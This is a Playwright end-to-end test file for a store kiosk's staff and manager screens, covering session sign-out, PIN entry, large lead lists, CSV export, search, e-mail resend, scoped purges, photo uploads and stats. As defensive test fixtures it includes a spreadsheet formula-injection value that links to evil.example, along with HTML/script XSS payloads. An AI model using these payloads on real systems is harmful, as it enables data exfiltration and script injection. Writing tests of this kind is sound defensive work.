import { test, expect, type Page } from "@playwright/test";
import fs from "node:fs";
import { MockBackend, seedTables, type Row } from "./support/mock-backend";
import { appErrors, attractCta, boot, BROKEN_TEXT, labelRe, T, tapToStart } from "./support/kiosk";
import { choose, openPlace, sampleSessions, signInAs } from "./support/staff";

// The staff areas against a backend with MORE data than one request can carry (PostgREST answers
// at most 1000 rows) and with customer-supplied text that tries to be clever. Signed in as each
// role through an already MFA-verified session; nothing here comes from production.

test.use({ serviceWorkers: "block", viewport: { width: 1366, height: 1024 } });
test.describe.configure({ timeout: T(90_000) });

const N = 2500;

/** What the numbers on screen must be, computed straight from the seeded rows. */
function expected(rows: Row[], now = Date.now()) {
  const ageMin = (r: Row) => (now - Date.parse(r.created_at)) / 60_000;
  return {
    all: rows.length,
    sent: rows.filter((r) => r.email_sent).length,
    processing: rows.filter((r) => !r.email_sent && ageMin(r) < 5).length,
    noEmail: rows.filter((r) => !r.email_sent && ageMin(r) >= 5 && r.discount_code).length,
    failed: rows.filter((r) => !r.email_sent && ageMin(r) >= 5 && !r.discount_code).length,
  };
}

async function openManager(page: Page, backend: MockBackend, role: "manager" | "consulente_responsabile" = "manager", store: string | null = null) {
  await signInAs(page, backend, role, store);
  const booted = await boot(page, { backend, storeId: store ?? "milano", path: "/manager" });
  await expect(page.getByRole("button", { name: "Customers", exact: true })).toBeVisible({ timeout: T(20_000) });
  return booted;
}

const withSessions = (rows: Row[]) => {
  const tables = seedTables();
  tables.quiz_sessions = rows;
  return new MockBackend(tables);
};

test.describe("the kiosk and staff sessions", () => {
  test("opening the kiosk ends a staff session left in the browser (Back button, abandoned login step)", async ({ page }) => {
    const backend = new MockBackend(seedTables());
    await signInAs(page, backend, "manager"); // the tab's storage holds a signed-in manager
    await boot(page, { backend });             // …and the kiosk page opens in it
    await backend.waitFor("/auth/v1/logout", { method: "POST", timeout: T(15_000) });
    expect(backend.calls("/auth/v1/logout", "POST")[0].query).toContain("scope=local");
    await expect.poll(() => page.evaluate(() => sessionStorage.getItem("sb-placeholder-auth-token")), { timeout: T(10_000) }).toBeNull();
  });

  test("…and when the sign-out request cannot reach the server (a dropped connection) the browser still forgets the session", async ({ page }) => {
    const backend = new MockBackend(seedTables());
    backend.fail("/auth/v1/logout", { kind: "abort" });
    await signInAs(page, backend, "manager");
    await boot(page, { backend });
    await backend.waitFor("/auth/v1/logout", { method: "POST", timeout: T(15_000) });
    await expect.poll(() => page.evaluate(() => sessionStorage.getItem("sb-placeholder-auth-token")), { timeout: T(10_000) }).toBeNull();
  });

  test("a kiosk with nobody signed in makes no sign-out call at all", async ({ page }) => {
    const { backend, t } = await boot(page);
    await expect(attractCta(page, t)).toBeVisible({ timeout: T(15_000) });
    expect(backend.calls("/auth/v1/logout")).toHaveLength(0);
  });
});

test.describe("the staff overlay of the kiosk", () => {
  const open = async (page: Page, backend: MockBackend) => {
    // the PIN of the deployment guide: six digits
    backend.functions.set("verify-pin", (body) => ({ body: { valid: body.pin_input === "246810", locked_seconds: 0 } }));
    const booted = await boot(page, { backend });
    await tapToStart(page, booted.t); // the store badge is on the welcome screen
    await page.getByRole("button", { name: /Milano/ }).click();
    return booted;
  };
  const type = async (page: Page, pin: string) => {
    for (const d of pin) await page.getByRole("button", { name: `Digit ${d}` }).click();
  };

  test("a six-digit PIN opens it; a wrong one, or no connection, says which", async ({ page }) => {
    const backend = new MockBackend(seedTables());
    const { t } = await open(page, backend);
    const confirm = page.getByRole("button", { name: t.admin.pinStep.confirm });
    await type(page, "246811");
    await confirm.click();
    await expect(page.getByText(t.changeEmail.pinError)).toBeVisible();

    backend.fail(/verify[-_](staff_)?pin/, { kind: "abort" });
    await type(page, "246810");
    await confirm.click();
    await expect(page.getByText(t.admin.pinStep.unreachable)).toBeVisible();

    backend.clearFaults();
    await type(page, "246810");
    await confirm.click();
    await expect(page.getByRole("button", { name: labelRe(t.admin.storeStep.saveAndReturn) })).toBeVisible();
    await expect(page.getByText(/waiting for a connection/)).toHaveCount(0); // nothing is waiting on this iPad
  });

  test("staff see how many leads are waiting for a connection — on an 11\" iPad in landscape too", async ({ page }) => {
    await page.setViewportSize({ width: 1194, height: 834 });
    const backend = new MockBackend(seedTables());
    backend.fail("/rest/v1/quiz_sessions", { kind: "abort" }, { method: "POST" });
    await page.addInitScript(() => localStorage.setItem("wb_claim_outbox", JSON.stringify(
      [1, 2].map((n) => ({ queuedAt: Date.now(), payload: { id: `00000000-0000-4000-8000-00000000000${n}`, email: `v${n}@example.com` } })))));
    const { t } = await open(page, backend);
    await type(page, "246810");
    await page.getByRole("button", { name: t.admin.pinStep.confirm }).click();
    await expect(page.getByText(labelRe(t.admin.storeStep.pendingLeads(2)))).toBeInViewport({ ratio: 1 });
    await expect(page.getByText("v1@example.com")).toHaveCount(0); // a count, never the people
    await expect(page.getByRole("button", { name: labelRe(t.admin.storeStep.goToConsulente) })).toBeInViewport({ ratio: 1 });
    // a screen shorter than the panel (or a longer list of stores): it scrolls inside itself — the kiosk page never does
    await page.setViewportSize({ width: 1133, height: 300 });
    const last = page.getByRole("button", { name: labelRe(t.admin.storeStep.activate) });
    await expect(last).not.toBeInViewport({ ratio: 1 }); // it really has to scroll
    await last.scrollIntoViewIfNeeded();
    await expect(last).toBeInViewport({ ratio: 1 });
  });
});

test.describe("manager · sessions", () => {
  test("every total is exact beyond 1000 rows, and the status buttons agree with the lists they open", async ({ page }) => {
    const rows = sampleSessions(N);
    const exp = expected(rows);
    const backend = withSessions(rows);
    const { errors } = await openManager(page, backend);
    await openPlace(page, "Customers");

    await expect(page.getByText(`${exp.all} sign-ups in all stores.`)).toBeVisible({ timeout: T(20_000) });
    await expect(page.getByText(`1–20 of ${exp.all}`)).toBeVisible();
    await page.getByRole("button", { name: "Filter" }).click();
    const status = (word: string, n: number) => page.getByRole("radio", { name: `${word} ${n}`, exact: true });
    await expect(status("All", exp.all)).toBeVisible();
    await expect(status("E-mail sent", exp.sent)).toBeVisible();
    await expect(status("Being sent now", exp.processing)).toBeVisible();
    await expect(status("Not sent, code ready", exp.noEmail)).toBeVisible();
    await expect(status("Not sent, no code", exp.failed)).toBeVisible();

    // the KPIs were read in pages of 1000: three requests for 2500 rows
    const kpiReads = backend.calls("/rest/v1/quiz_sessions", "GET").filter((r) => r.query.includes("select=id%2Cemail_sent"));
    expect(kpiReads.length).toBeGreaterThanOrEqual(3);

    // "Not sent, no code" is a database filter: the pager and the total follow it, whichever page the rows were on
    await status("Not sent, no code", exp.failed).click();
    await page.getByRole("button", { name: "Done" }).click();
    await expect(page.getByText("Only: Not sent, no code")).toBeVisible();
    await expect(page.getByText(`1–20 of ${exp.failed}`)).toBeVisible({ timeout: T(15_000) });
    const states = page.locator("main .s-end-col .s-state");
    await expect(states.first()).toHaveText("No code");
    await expect(states.filter({ hasNotText: "No code" })).toHaveCount(0);

    expect(BROKEN_TEXT.test(await page.locator("body").innerText())).toBe(false);
    expect(appErrors(errors)).toEqual([]);
  });

  test("the CSV export contains every lead, and no cell can run as a formula", async ({ page }) => {
    const rows = sampleSessions(N);
    // a hostile lead written straight through the API, bypassing the kiosk's form
    Object.assign(rows[5], { nome: '=HYPERLINK("http://evil.example/?"&A2,"click")', cognome: "+SUM(1)", product_name: "@cmd" });
    const backend = withSessions(rows);
    await openManager(page, backend);
    await openPlace(page, "Customers");
    await expect(page.getByText(`${N} sign-ups in all stores.`)).toBeVisible({ timeout: T(20_000) });

    const [download] = await Promise.all([page.waitForEvent("download"), choose(page, "More about the customers", /Export/)]);
    const csv = fs.readFileSync(await download.path(), "utf8").replace(/^\uFEFF/, "");
    const lines = csv.split("\r\n");
    expect(lines).toHaveLength(N + 1); // header + every lead — not the first 1000
    expect(csv).not.toMatch(/(^|,)"[=+\-@]/m); // no cell starts with a formula character
    expect(csv).toContain('"\t=HYPERLINK(');
    expect(csv).toContain("lead2499@example.com");
  });

  test("searching for text full of query syntax does not break the list", async ({ page }) => {
    const backend = withSessions(sampleSessions(60));
    await openManager(page, backend);
    await openPlace(page, "Customers");
    const search = page.getByRole("searchbox", { name: "Code, name or e-mail" });
    await expect(search).toBeVisible({ timeout: T(15_000) });
    await search.fill('Smith (Jr), "x"%_');
    // the filter that reaches the database: four conditions, each value inside its own quotes
    const orFilter = () => {
      const hit = backend.calls("/rest/v1/quiz_sessions", "GET").map((r) => new URLSearchParams(r.query).get("or")).filter(Boolean).at(-1);
      return hit ?? null;
    };
    await expect.poll(orFilter, { timeout: T(10_000) }).not.toBeNull();
    const conditions: string[] = [];
    let depth = 0, quoted = false, cur = "";
    const inner = orFilter()!.replace(/^\(|\)$/g, "");
    for (let i = 0; i < inner.length; i++) {
      const c = inner[i];
      if (quoted && c === "\\") { cur += c + inner[++i]; continue; }
      if (c === '"') quoted = !quoted;
      if (!quoted && c === ",") { conditions.push(cur); cur = ""; continue; }
      cur += c; depth += 0;
    }
    conditions.push(cur);
    expect(quoted, "an unbalanced quote would let the term change the filter").toBe(false);
    expect(conditions.map((c) => c.split(".ilike.")[0])).toEqual(["email", "discount_code", "nome", "cognome"]);
    for (const c of conditions) expect(c).toMatch(/^[a-z_]+\.ilike\.".*"$/);
    await expect(page.getByTestId("error-boundary")).toHaveCount(0);
  });

  test("an e-mail that failed can be sent again; the page waits for the provider, and explains a refusal", async ({ page }) => {
    const hoursAgo = (h: number) => new Date(Date.now() - h * 3_600_000).toISOString();
    const lead = (n: number, over: Row): Row => ({ ...sampleSessions(1)[0], id: `00000000-0000-4000-8000-00000000010${n}`, nome: `Lead${n}`, cognome: "Test",
      email: `lead${n}@example.com`, email_sent: false, discount_code: null, code_redeemed: false, code_redeemed_at: null, email_reserved_at: null, ...over });
    const rows = [
      lead(1, { created_at: hoursAgo(2) }),
      lead(2, { created_at: hoursAgo(3), discount_code: "SUP-0000000210" }),
      lead(3, { created_at: hoursAgo(30) }), // too old
      lead(4, { created_at: hoursAgo(26), email_sent: true, email_reserved_at: hoursAgo(5), discount_code: "SUP-0000000410" }), // sent late: still good
    ];
    const backend = withSessions(rows);
    backend.rpc.set("resend_session_email", ({ p_session_id }) => {
      if (p_session_id !== rows[0].id) return "rate_limited";
      setTimeout(() => Object.assign(backend.rows("quiz_sessions").find((r) => r.id === p_session_id)!, { email_sent: true, email_reserved_at: new Date().toISOString(), discount_code: "SUP-0000000110" }), 1000);
      return "queued";
    });
    await openManager(page, backend);
    await openPlace(page, "Customers");
    const resend = page.getByRole("button", { name: "Send the e-mail again" }), ticket = page.getByRole("region", { name: "Code" });
    const openLead = async (n: number, state: string) => { await page.getByRole("button", { name: new RegExp(`Lead${n} Test`) }).click(); await expect(ticket.getByRole("status")).toContainText(state); };
    await openLead(3, "No code"); // too old: no second e-mail, and it says why
    await expect(resend).toHaveCount(0);
    await expect(ticket.getByText(/Too late to send it again/)).toBeVisible();
    await openLead(4, "Valid"); // sent already
    await expect(resend).toHaveCount(0);
    await openLead(2, "Valid");
    await expect(resend).toHaveCount(1);

    await openLead(1, "No code yet");
    await resend.click();
    await expect(page.getByRole("button", { name: "Sending…" })).toBeVisible();
    await expect(page.getByText("E-mail sent to lead1@example.com.")).toBeVisible({ timeout: T(15_000) });
    await expect(ticket.getByText("SUP-0000000110")).toBeVisible({ timeout: T(10_000) }); // the open ticket has the new code
    await expect(ticket.getByRole("status")).toContainText("Valid");
    await expect(resend).toHaveCount(0);

    await openLead(2, "Valid");
    await resend.click();
    await expect(page.getByText(/got another e-mail less than an hour ago/)).toBeVisible({ timeout: T(10_000) });
    expect(backend.calls("rpc/resend_session_email").map((r) => r.body)).toEqual([{ p_session_id: rows[0].id }, { p_session_id: rows[1].id }]);
    await expect(resend).toBeEnabled({ timeout: T(10_000) });
  });

  test("a store responsible only ever asks for their own store — and purges only that one", async ({ page }) => {
    const rows = sampleSessions(300);
    const backend = withSessions(rows);
    backend.rpc.set("purge_sessions_older_than", () => 7);
    await openManager(page, backend, "consulente_responsabile", "milano");
    // no part in what belongs to every store: no More, no questions, e-mail or staff — nor by typing the address
    await expect(page.getByRole("navigation", { name: "Places" }).first().getByRole("button")).toHaveText(["Products", "Customers", "Stats", "Guides", "History"]);
    await openPlace(page, "Customers");
    await expect(page.getByRole("heading", { name: "Customers in Milano" })).toBeVisible();
    await expect(page.getByText(/^\d+ sign-ups\./)).toBeVisible({ timeout: T(20_000) });
    for (const r of backend.calls("/rest/v1/quiz_sessions", "GET")) {
      expect(decodeURIComponent(r.query), `${r.query}`).toContain("store_id=eq.milano");
    }
    await choose(page, "More about the customers", /Delete old sign-ups/);
    await expect(page.getByRole("alertdialog")).toContainText("Milano");
    await page.getByRole("button", { name: "Cancel" }).click(); // Cancel deletes nothing
    await expect(page.getByRole("alertdialog")).toHaveCount(0);
    expect(backend.calls("rpc/purge_sessions_older_than")).toHaveLength(0);
    await choose(page, "More about the customers", /Delete old sign-ups/);
    await page.getByRole("button", { name: "Delete", exact: true }).click();
    await expect.poll(() => backend.calls("rpc/purge_sessions_older_than").length, { timeout: T(10_000) }).toBe(1);
    expect(backend.calls("rpc/purge_sessions_older_than")[0].body).toEqual({ p_days: 7, p_store_id: "milano" });
  });

  test("a failing purge says so instead of announcing '0 sign-ups deleted'", async ({ page }) => {
    const backend = withSessions(sampleSessions(100));
    backend.fail("rpc/purge_sessions_older_than", { kind: "status", status: 403, body: { code: "42501", message: "forbidden: caller is not a manager" } });
    await openManager(page, backend);
    await openPlace(page, "Customers");
    await choose(page, "More about the customers", /Delete old sign-ups/);
    await expect(page.getByRole("alertdialog")).toContainText("in all stores");
    await page.getByRole("button", { name: "Delete", exact: true }).click();
    await expect(page.getByText(/Could not delete the old sign-ups/)).toBeVisible({ timeout: T(10_000) });
    await expect(page.getByText(/sign-ups deleted/)).toHaveCount(0);
  });
});

test.describe("manager · product photos", () => {
  // the pictures ARE re-encoded by a real browser here: the unit tests can only stub the canvas
  test("a cut-out stays transparent and is trimmed; a photo with a background stays a JPEG", async ({ page }) => {
    await openManager(page, new MockBackend());
    await page.locator('[data-product="aurae-pulse-pro"] .s-open').click({ timeout: T(20_000) });
    const input = page.locator('input[type="file"][accept="image/*"]');
    await expect(input).toBeAttached({ timeout: T(20_000) }); // the catalogue is in: no request is left waiting for an answer
    // Playwright's WebKit cannot open a blob: picture while requests are intercepted (Safari can): from here on the page answers itself
    await page.context().unrouteAll({ behavior: "ignoreErrors" });
    await page.evaluate(() => {
      const real = window.fetch;
      const w = window as unknown as { uploads: Array<{ path: string; base64: string }> };
      w.uploads = [];
      window.fetch = async (input, init) => {
        const url = new URL(input instanceof Request ? input.url : String(input), location.href);
        if (!url.pathname.includes("/storage/v1/object/product-images/")) return /^https?:/.test(url.protocol) && url.origin !== location.origin ? new Response("[]", { status: 200 }) : real(input, init);
        const body = init?.body;
        const file = body instanceof FormData ? [...body.values()].find((v): v is File => v instanceof File)! : (body as Blob);
        const bytes = new Uint8Array(await file.arrayBuffer());
        let text = "";
        for (let i = 0; i < bytes.length; i += 32768) text += String.fromCharCode(...bytes.subarray(i, i + 32768));
        w.uploads.push({ path: url.pathname, base64: btoa(text) });
        return new Response(JSON.stringify({ Key: "k", path: "p" }), { status: 200, headers: { "content-type": "application/json" } });
      };
    });
    const uploads = async () => (await page.evaluate(() => (window as unknown as { uploads: Array<{ path: string; base64: string }> }).uploads))
      .map((u) => ({ path: u.path, body: Buffer.from(u.base64, "base64") }));
    await input.setInputFiles("public/products/echobox-riff.png"); // 1683 × 939, the radio fills 1171 × 764 of it
    await expect.poll(async () => (await uploads()).length, { timeout: T(20_000) }).toBe(1);
    const [cutOut] = await uploads();
    expect(cutOut.path).toMatch(/\.png$/);
    const png = cutOut.body;
    expect(png.readUInt32BE(16)).toBeGreaterThan(1165);
    expect(png.readUInt32BE(16)).toBeLessThan(1185);
    expect(png.readUInt32BE(20)).toBeLessThan(780);
    const corners = await page.evaluate(async (b64) => {
      const bitmap = await createImageBitmap(await (await fetch(`data:image/png;base64,${b64}`)).blob()).catch(() => null);
      if (!bitmap) return null;
      const c = new OffscreenCanvas(bitmap.width, bitmap.height).getContext("2d")!;
      c.drawImage(bitmap, 0, 0);
      return [[0, 0], [bitmap.width - 1, 0]].map(([x, y]) => c.getImageData(x, y, 1, 1).data[3]);
    }, png.toString("base64")).catch(() => null);
    if (corners) expect(Math.max(...corners)).toBeLessThan(25); // the CSP may refuse the data: address: the size above still proves the trim
    expect(png[25], "colour type 6 = RGB + alpha").toBe(6);

    await expect(input).toBeEnabled({ timeout: T(10_000) });
    await input.setInputFiles({ name: "shelf.jpg", mimeType: "image/jpeg", buffer: fs.readFileSync("docs/design/vitrine/approved.jpg") });
    await expect.poll(async () => (await uploads()).length, { timeout: T(20_000) }).toBe(2);
    const photo = (await uploads())[1];
    expect(photo.path).toMatch(/\.jpg$/);
    expect(photo.body.subarray(0, 3)).toEqual(Buffer.from([0xff, 0xd8, 0xff]));
  });
});

test.describe("stats", () => {
  test("totals beyond 1000 sessions, and a funnel that follows the selected store", async ({ page }) => {
    const rows = sampleSessions(N);
    const backend = withSessions(rows);
    // funnel events: milano converts 3 of 4 results, lisboa 1 of 4
    const events = (store: string, started: number, shown: number, claimed: number) => [
      ...Array.from({ length: started }, () => ({ funnel_key: crypto.randomUUID(), event_type: "quiz_started", store_id: store, created_at: new Date().toISOString() })),
      ...Array.from({ length: shown }, () => ({ funnel_key: crypto.randomUUID(), event_type: "result_shown", store_id: store, created_at: new Date().toISOString() })),
      ...Array.from({ length: claimed }, () => ({ funnel_key: crypto.randomUUID(), event_type: "claimed", store_id: store, created_at: new Date().toISOString() })),
    ];
    backend.tables.quiz_funnel_events = [...events("milano", 5, 4, 3), ...events("lisboa", 5, 4, 1)];
    await signInAs(page, backend, "manager");
    const { errors } = await boot(page, { backend, path: "/stats?period=all" });

    const total = page.locator(".s-answer .s-big");
    await expect(total).toHaveText(String(N), { timeout: T(20_000) });
    await expect(page.getByText("4 of 8")).toBeVisible(); // every store: 4 claimed of 8 results shown

    // pick one store: the sessions AND the funnel follow it
    await choose(page, "All stores: choose the store", "Milano");
    await expect(page.getByText("3 of 4")).toBeVisible({ timeout: T(10_000) });
    await expect(total).toHaveText(String(rows.filter((r) => r.store_id === "milano").length));
    const funnelReads = backend.calls("/rest/v1/quiz_funnel_events").filter((r) => r.query.includes("store_id=eq.milano"));
    expect(funnelReads.length).toBeGreaterThanOrEqual(3);
    expect(BROKEN_TEXT.test(await page.locator("body").innerText())).toBe(false);
    expect(appErrors(errors)).toEqual([]);
  });

  test("a store that has 1,200 sessions is charted completely (50 000-row cap not reached, no warning)", async ({ page }) => {
    const backend = withSessions(sampleSessions(1200));
    await signInAs(page, backend, "manager");
    await boot(page, { backend, path: "/stats?period=all" });
    await expect(page.locator(".s-answer .s-big")).toHaveText("1200", { timeout: T(20_000) });
    await expect(page.getByText(/More sign-ups exist than can be counted/)).toHaveCount(0);
  });
});

test.describe("reset password", () => {
  test("the page is in English like the rest of the staff UI", async ({ page }) => {
    await boot(page);
    await page.goto("/reset-password", { waitUntil: "domcontentloaded" });
    await expect(page.getByRole("heading", { name: "New password" })).toBeVisible();
    const text = await page.locator("body").innerText();
    expect(text).not.toMatch(/Nuova|Verifica|Salva|Conferma|password dimenticata/i);
  });
});

test.describe("every staff area survives hostile and missing data", () => {
  test("leads with no name, huge names, emoji and markup render as text", async ({ page }) => {
    const rows = sampleSessions(30);
    Object.assign(rows[1], { nome: null, cognome: null });
    Object.assign(rows[2], { nome: "N".repeat(100), cognome: "S".repeat(100) });
    Object.assign(rows[3], { nome: "<img src=x onerror=window.__pwned=1>", cognome: "<script>window.__pwned=1</script>", product_name: "<b onmouseover=window.__pwned=1>x</b>" });
    Object.assign(rows[4], { nome: "😀🎉", cognome: "\u202eRTL\u202c", email: "weird+tag@sub.example.co.uk" });
    const backend = withSessions(rows);
    await openManager(page, backend);
    await openPlace(page, "Customers");
    await expect(page.getByText("lead1@example.com")).toBeVisible({ timeout: T(20_000) }); // no name: the address stands for it
    await page.getByRole("button", { name: new RegExp("N".repeat(100)) }).click();
    await expect(page.getByRole("region", { name: "Code" }).getByText("lead2@example.com")).toBeVisible();
    await page.getByRole("button", { name: /<img src=x/ }).click();
    await expect(page.getByRole("region", { name: "Code" }).getByText("<script>", { exact: false })).toBeVisible();
    expect(await page.evaluate(() => document.documentElement.scrollWidth - innerWidth)).toBeLessThanOrEqual(0);
    expect(await page.evaluate(() => (window as unknown as { __pwned?: number }).__pwned)).toBeUndefined();
    await page.goto("/stats", { waitUntil: "domcontentloaded" });
    await expect(page.locator(".s-answer .s-big")).toBeVisible({ timeout: T(20_000) });
    expect(await page.evaluate(() => (window as unknown as { __pwned?: number }).__pwned)).toBeUndefined();
    await page.getByRole("button", { name: /^See all/ }).click(); // …and the list of people behind the numbers
    await expect(page.getByText("lead2@example.com")).toBeVisible();
    expect(await page.evaluate(() => (window as unknown as { __pwned?: number }).__pwned)).toBeUndefined();
    await expect(page.getByTestId("error-boundary")).toHaveCount(0);
  });

  test("the backend answering 500 to everything shows an error state, not a crash", async ({ page }) => {
    const backend = withSessions(sampleSessions(50));
    backend.fail(/\/rest\/v1\/quiz_(sessions|funnel_events)/, { kind: "status", status: 500 });
    await signInAs(page, backend, "manager");
    await boot(page, { backend, path: "/stats" });
    await expect(page.getByText(/Unable to load data/)).toBeVisible({ timeout: T(20_000) });
    await expect(page.getByTestId("error-boundary")).toHaveCount(0);
  });
});
